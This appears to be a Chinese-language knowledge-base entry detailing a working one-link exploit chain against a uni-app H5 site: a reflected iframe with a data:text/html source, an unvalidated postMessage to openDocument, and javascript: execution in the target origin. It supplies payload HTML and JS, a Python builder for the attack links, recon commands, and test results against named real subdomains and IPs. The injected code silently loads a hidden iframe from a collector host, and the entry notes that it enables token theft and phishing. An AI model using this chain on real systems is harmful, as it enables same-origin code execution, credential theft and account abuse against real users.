# 一条链接闭环：反射 iframe(data:text/html) → 内层 postMessage → uni openDocument(javascript:) → 同源任意 JS

## 1. 一句话结论

目标 H5（uni-app + uView `u-parse`/mp-html）把 hash 路由 query 当富文本渲染，且 iframe 在
`trustTags` 白名单内、`src` 允许 `data:text/html`（`;charset` / `;base64` 变体均可）并真实加载执行。
内层 data 页向 `parent` 投递 `WEB_INVOKE_APPSERVICE` / `openDocument`，uni-app 运行时**不校验 origin**，
`openDocument` 在 H5 端即 `window.open(filePath)`，于是 `javascript:` 在目标源执行任意 JS。
**最终只需受害者打开一条目标站链接**（无需第三方页面、无需登录），即可把任意隐藏 iframe 静默挂入目标文档，
并可读写该源 localStorage（登录 token 等）、改写该源 DOM。

与泛用打法（KB 579）的区别：579 需要受害者先访问验证者页面/窗口；本条是**一条自包含链接**，
且修正了同目标 KB 824「mp-html iframe 不能升级为 JS 执行」的边界——`id` 虽被解析器丢弃，
但脚本是在 `javascript:` 里动态 `createElement` 的，属性完全保真。

## 2. 前置条件（四条全中才成立）

1. 富文本渲染器把 iframe 从 `ignoreTags` 移除并加入 `trustTags`
   （静态判据：`ignoreTags["iframe"]=void 0` + `trustTags["iframe"]=!0`；
   渲染处形如 `("iframe",{style:attrs.style,attrs:{allowfullscreen,frameborder,src}})`）；
2. `chunk-vendors.<hash>.js` 中全局 message 监听只校验 `type==="WEB_INVOKE_APPSERVICE"`，
   **体内无 `e.origin` / `e.source` 比较**，随后按 `data.name` 动态派发 `uni[name](arg)`；
3. `uni.openDocument` 的 H5 实现是 `window.open(filePath)`
   （不是 `is not yet implemented` 的 stub，见 KB 596 的反例）；
4. 响应无 `Content-Security-Policy` 的 `frame-src`/`default-src` 拦截（无 `X-Frame-Options` 更好，
   但本链不需要验证者页 iframe 目标，只用于自动化取证）。

## 3. 30 秒静态判据

```bash
curl -skI --noproxy '*' 'https://TARGET/' \
  | grep -iE 'x-frame-options|content-security-policy'

curl -sk --noproxy '*' 'https://TARGET/' | grep -o '/static/js/[^"]*'
curl -sk --noproxy '*' 'https://TARGET/static/js/chunk-vendors.<hash>.js' \
  | grep -o 'WEB_INVOKE_APPSERVICE\|addEventListener("message"\|openDocument'
```

命中后人工确认监听器体内没有 origin 比较、`openDocument` 附近是 `window.open(`。
富文本侧（chunk 字符串表可能混淆，先解混淆再 grep）：

```bash
grep -o 'ignoreTags\|trustTags\|iframe' *.js
```

## 4. Payload 构造

### 4.1 内层 data 页（在目标源内运行，向 parent 投递）

```html
<script>
setInterval(function () {
  parent.postMessage({
    type: 'WEB_INVOKE_APPSERVICE',
    data: { name: 'openDocument', arg: { filePath: 'javascript:PAYLOAD' } },
    pageId: 1
  }, '*');
}, 500);
</script>
```

必须持续投递：uni 运行时 mounted 后监听才生效，单发易落空。

### 4.2 javascript: 载荷（同源任意 JS）

`openDocument` 由 `window.open(filePath)` 打开，新窗口与目标同源，`window.opener.document`
就是目标文档：

```js
(function () {
  var t = window.opener.document;
  var f = t.createElement('iframe');
  f.id = '<ID>';
  f.src = 'https://<COLLECTOR_HOST>/s/<SCRIPT_ID>';
  f.style.cssText = 'position:fixed;width:0;height:0;left:-1000px;border:0';
  t.body.appendChild(f);
})()
```

动/静态插入均可；动态插入不落盘、不持久，**curl 抓源码永远 grep 不到 marker，不能据此判否**。

### 4.3 组装（两层 URL-encode）

```python
import json, urllib.parse, base64

inner = ('<script>setInterval(function(){parent.postMessage({type:"WEB_INVOKE_APPSERVICE",'
         'data:{name:"openDocument",arg:{filePath:"javascript:PAYLOAD"}},pageId:1},"*")},500)</script>')
data_url = 'data:text/html;charset=utf-8,' + urllib.parse.quote(inner, safe='')
# 变体：'data:text/html;base64,' + base64.b64encode(inner.encode()).decode()

outer = '<iframe src="%s"></iframe>' % data_url.replace('"', '&quot;')

# 通道 A：作品详情（JSON content）
print('https://TARGET/#/pages/mine/myOre/theCreationDetail?info='
      + urllib.parse.quote(json.dumps({"content": outer})))

# 通道 B：协议页（data 直接就是富文本）
print('https://TARGET/#/pages/change/agreement?data=' + urllib.parse.quote(outer))
```

要点：
- 参数必须放在 `#` 之后（hash 路由，服务端/WAF 日志看不到）；
- 内层先 encode，外层 src 属性值再 encode 一次；漏一层 → 页面空白/iframe 不出现；
- `data:text/html;charset=utf-8,` 与 `data:text/html;base64,` 在该目标都被原样保留并执行脚本；
- iframe 上 `id` 属性在 mp-html 解析阶段会被丢弃，但本链的 `id` 是 `javascript:` 里
  `createElement` 后赋的，**不受影响**，可原样保真。

## 5. 判据（成立 / 不成立）

跨源页面读不到目标 frame 的 DOM 与 localStorage，必须用浏览器自动化在 frame 内取证：

| 检查项 | 成立现象 |
| --- | --- |
| 元素 | `frame.evaluate(()=>document.querySelectorAll('iframe#<ID>'))` 命中，`src`/`style` 原样 |
| 隐藏 | `offsetWidth=0`、`offsetHeight=0`；注入前后 `body.scrollHeight` 不变；移除注入元素后仍不变 |
| 同源 | 注入 JS 读到的 `Object.keys(localStorage)` 与目标页自身一致；或 data: 内层页访问 localStorage 抛 `SecurityError` 而注入脚本不抛 |
| 网络 | 出现对 `<COLLECTOR_HOST>/s/<SCRIPT_ID>` 的 `type=document` 请求（托管侧 5xx 只说明落地内容不可用，不影响注入成立） |

最强闭环：用读到的 token 调一次该源业务接口返回 200（仅在授权范围内做）。

## 6. 阴性对照（必做）

- 外层 iframe `src=javascript:` → no-op（frame url 为空、不执行）；
- content 为纯文本 → 不产 iframe；
- `type` 写错（如 `WRONG_TYPE`）→ 无反应；
- `filePath=about:blank` → 不产控制 iframe；
- 内层页无脚本 → 不产控制 iframe。

## 7. 常见失败原因

| 现象 | 原因 / 处理 |
| --- | --- |
| iframe 元素都不出现 | u-parse 的 ignoreTags 未移除 iframe；或两层 encode 漏了一层 |
| 元素出现但无内层请求 | CSP `frame-src`/`default-src` 未放行 `data:`，看响应头与 DevTools CSP 报错；改 JS 动态插入版本（createElement + src）再试，不要直接判死 |
| 消息无反应 | 目标不是 uni-app H5；或投递早于运行时 mounted（保持 500ms 重复投递 ≥3 次） |
| `openDocument is not yet implemented` | 该 build 的 openDocument 是 stub，本链不存在（见 KB 596），换 `setStorage`/`request` 等 API 做动作证明 |
| 真实浏览器里 javascript: 窗口被拦 | `window.open` 非用户手势，弹窗拦截；headless 不拦。需引导一次点击，或改用同源跳转承载 |
| curl 抓源码 grep 不到 marker | 注入是运行时动态 DOM，静态抓取结构性不可达；改用浏览器导出 DOM / frame.evaluate 取证 |
| 托管域 5xx/超时 | 只影响落地内容，不影响「同源 JS 已执行」这一判据；如实分开记录，不要混判 |
| 换了子域就重新逆向 | 先做首页 md5 + chunk-vendors md5 比对（见 §11），同构建直接换 host |

## 8. 影响与边界

- **同源任意 JS**：可读该源全部 localStorage（token、用户信息、埋点 UUID 等）、改 DOM、
  以受害者身份发同源请求；配合 SPA 的 bearer 拦截器即可打后端（服务端接受性需另行验证）。
- **一条链接传播**：链接本身就在目标域下，钓鱼可信度高；受害者无需登录也能触发注入，
  登录用户则额外承担凭据泄露。
- **不留痕**：动态插入不持久，关页即失；要全站驻留需另找存储型回显面。
- **浏览器差异**：`window.open` 的非手势弹窗策略、`data:` 顶层导航策略在各浏览器不同，
  失败时先看 console 的拦截提示，不要直接判死。

## 9. 关联条目

- KB 555：uni-app `WEB_INVOKE_APPSERVICE` 无 origin 校验根因（跨源调用任意 uni API）。
- KB 579：同根因的通用升级链（`openDocument(javascript:)` / `setStorage` 会话固定），需验证者页。
- KB 824：同目标 u-parse iframe 反射注入，确认 iframe 可控但判定「不能升级为 JS 执行」；
  本条用 `data:text/html` 承载内层脚本把该结论推进为**一条链接即 JS 执行**。
- KB 559 / KB 753：同目标 `/api/Wallet/upload` 零鉴权但只收真图片，SVG/HTML 被拒，不能当托管落地页
  （m1.st 这一轮再次确认：上传域 image.st 只回显真图片，仍走外部托管控制通道）。

## 10. 同构建的第三处：h5test 域名已 NXDOMAIN，但 vhost 仍活在生产 IP 上（finding#340，low）

- **现象**：`h5test.st.xunying.co` 在 223.5.5.5 / 119.29.29.29 / 8.8.8.8 三处公共 DNS 均为 NXDOMAIN；
  但带 `Host: h5test.st.xunying.co` 打到 112.124.24.169 / 47.110.43.155 仍返回 200 / 4150B /
  `etag "6a93b521-1036"`，body md5 `e0dbfc5c62d1c1aafa0652e24061665b` 与 `https://h5.st.xunying.co/`
  **逐字节相同**；`/static/js/chunk-vendors.6877b999.js` 1,560,827B、md5 `5672755…` 与 h5.st 同哈希
  （即不是独立构建，区别于 devh5）；无 `Content-Security-Policy`、无 `X-Frame-Options`。
- **复现**：Chromium `--host-resolver-rules="MAP h5test.st.xunying.co 112.124.24.169" --no-proxy-server`
  打开同一条单 URL，`#/pages/mine/myOre/theCreationDetail?info=` 与 `#/pages/change/agreement?data=`
  两路由均命中：DOM 中 `id="__control channelframe"` / `src` / `style` 原样保留，
  `offsetWidth=offsetHeight=0`、`left:-1000px`，注入前后 `body.scrollHeight` 均为 800；
  network 记录到对 `https://7367049598.shenma.my/s/7367049598` 的请求，resp **522**（上游当前不可用，
  如实记录，不据此判否）。
- **定级/边界**：链路成立但该 host 无 DNS，真实用户按域名不可达 → **low**；一旦该名被任何内部/测试
  DNS 解析即与 h5.st 等价。
- **可复用手法（vhost ≠ DNS）**：把历史 DNS 记录里出现过的旧主机名逐个用 `Host` 头打到已知生产 IP，
  比对首页 md5 与 `chunk-vendors` md5：相同 → 同一 PoC 直接复用，不必重新逆向；不同 → 独立构建
  （如 devh5），需单独过四要素静态判据。

## 11. 第四处：m1.st.xunying.co —— DNS 真实可解析的同构建 SPA（finding#350，medium）

### 11.1 为什么值得单独记一条位置

前三点里，h5.st 是生产主站，devh5 是独立 dev 构建（要重过静态判据），h5test 是 NXDOMAIN 的 vhost
（用户按域名不可达）。`m1.st.xunying.co` 是**除 h5.st 外唯一 DNS 真实可解析、且与生产逐字节同构建**
的植入点：真实用户可达、无需改 PoC、无 CSP 阻挡，因此不是"又一个 vhost"，而是接替 h5.st 的**生产级
备用植入面**（若 h5.st 被加固/下线仍有一条真域名可用的等价链）。

### 11.2 三连验证（决定能否直接复用）

```bash
# 1) DNS 三处公共解析器一致
dig +short @223.5.5.5     m1.st.xunying.co    # 8.136.204.28
dig +short @119.29.29.29  m1.st.xunying.co    # 8.136.204.28
dig +short @8.8.8.8       m1.st.xunying.co    # 8.136.204.28

# 2) 首页逐字节比对（与 h5.st）
curl -sk --noproxy '*' https://m1.st.xunying.co/ | wc -c; md5sum
# 4150B / e0dbfc5c62d1c1aafa0652e24061665b

# 3) 前端 bundle 比对（决定"同一构建"）
curl -sk --noproxy '*' https://m1.st.xunying.co/static/js/chunk-vendors.6877b999.js | wc -c; md5sum
# 1,560,827B / 567275544cf9a01a3bad14d08efcb023（= h5.st）
curl -skI --noproxy '*' https://m1.st.xunying.co/ | grep -iE 'content-security-policy|x-frame-options'
# 0 命中
```

TLS 证书 SAN 为 `*.st.xunying.co`，说明该名属同域证书体系内的一级子域，不是野 vhost。
首页 `index.js` md5 亦与 h5.st 一致（`2abe182423677f09ca…`），进一步排除"只是静态站点同首页"的可能。

### 11.3 复现（PoC 零改动，仅换 host）

```text
https://m1.st.xunying.co/#/pages/mine/myOre/theCreationDetail?info=<urlencode(JSON {"content":"<iframe src=\"data:text/html;base64,...\">"})>
https://m1.st.xunying.co/#/pages/change/agreement?data=<urlencode(<iframe src="data:text/html;base64,...">)>
内层 data 页：setInterval(parent.postMessage({type:'WEB_INVOKE_APPSERVICE',
              data:{name:'openDocument',arg:{filePath:'javascript:...'}}},'*'),500)
javascript: 内：window.opener.document 上 createElement('iframe')，id/src/style 原样赋给控制 iframe
```

无头 Chromium 取证（Playwright，`--no-proxy-server --ignore-certificate-errors`）两条路由均得到：

```json
{"id":"__control channelframe","src":"https://<COLLECTOR_HOST>/s/<SCRIPT_ID>",
 "style":"position: fixed; width: 0px; height: 0px; left: -1000px; border: 0px;",
 "w":0,"h":0,"rectW":0,"rectH":0,"rectX":-1000,"parent":"BODY"}
```

即任务指定的 `__control channelframe` 在 **m1.st 源内**被静默挂载，`id`/`src`/`style` 一字未改。

### 11.4 不占布局的证明（本案必须做，不能只看 0×0）

同一 `theCreationDetail` 路由做三组对照：

| 场景 | body.scrollHeight |
| --- | --- |
| 良性文本 `<p>BENIGN…</p>` | 800 |
| 注入控制 iframe | 800 |
| 页面内 remove 该 iframe 后 | 800 |

干净重载 `https://m1.st.xunying.co/#/` 时 DOM 中无该 iframe（说明注入随页面生命周期消失，不持久）。
`position:fixed` + `width/height:0` + `left:-1000px` + `border:0` 是既隐藏又不触发布局位移的最小组合；
**只测 offsetWidth/Height=0 不够**，必须同时对比 `scrollHeight`（fixed 元素本就不参与流式布局，
真正要防的是某些页面把 iframe 重新 append 到流式容器里）。

### 11.5 当前缺口（如实标注，不算失败）

- 控制通道 `https://<COLLECTOR_HOST>/s/<SCRIPT_ID>` 当前 **522**（第三方源站阻塞）：
  页内 network 有 `type=document` 请求但 `ERR_ABORTED`，本机 curl 直连亦 522/16B。
  这只说明"落地内容暂不可用"，**注入与同源 JS 执行已成立**。
- `curl https://m1.st.xunying.co/ | grep '__control channelframe'` = 0 命中，属 hash 路由 SPA
  结构性不可达，不能当否证。
- 若要闭环到"读取该源 localStorage / 调业务接口"，需等控制通道恢复，或改成内联 payload
  （不依赖外部托管）在 `javascript:` 里直接完成动作。

### 11.6 通用复用手法：同域同构建子域枚举

1. 拿到一个已成立的 H5 目标后，从证书 SAN、前端配置（`image_domain`、`*_api` 字段）、
   历史 DNS / 证书透明度日志收集 `*.<root>` 候选主机名；
2. 对每个候选做「dig 三解析器 → 首页 md5 → chunk-vendors md5」三步；
3. 首页与 bundle 双 md5 相同 → **同一构建，PoC 直接换 host，零成本多一个植入点**；
   bundle 不同但首页同 → 独立构建（如 devh5），需重过四要素；
4. 定级看可达性：DNS 真实可解析 → 按真实用户面（medium/high）；NXDOMAIN 仅 vhost → low。

## 12. 关联条目补充

- KB 753：`/api/Wallet/upload` 零鉴权但只收真图片（png/jpg/jpeg/gif/bmp/webp），
  `html`/`svg` 一律被拒；目标是 `image.st.xunying.co` 公开托管，但**不能**作为 HTML/SVG 落地页，
  故本链的落地/控制通道只能走外部托管或内联 payload。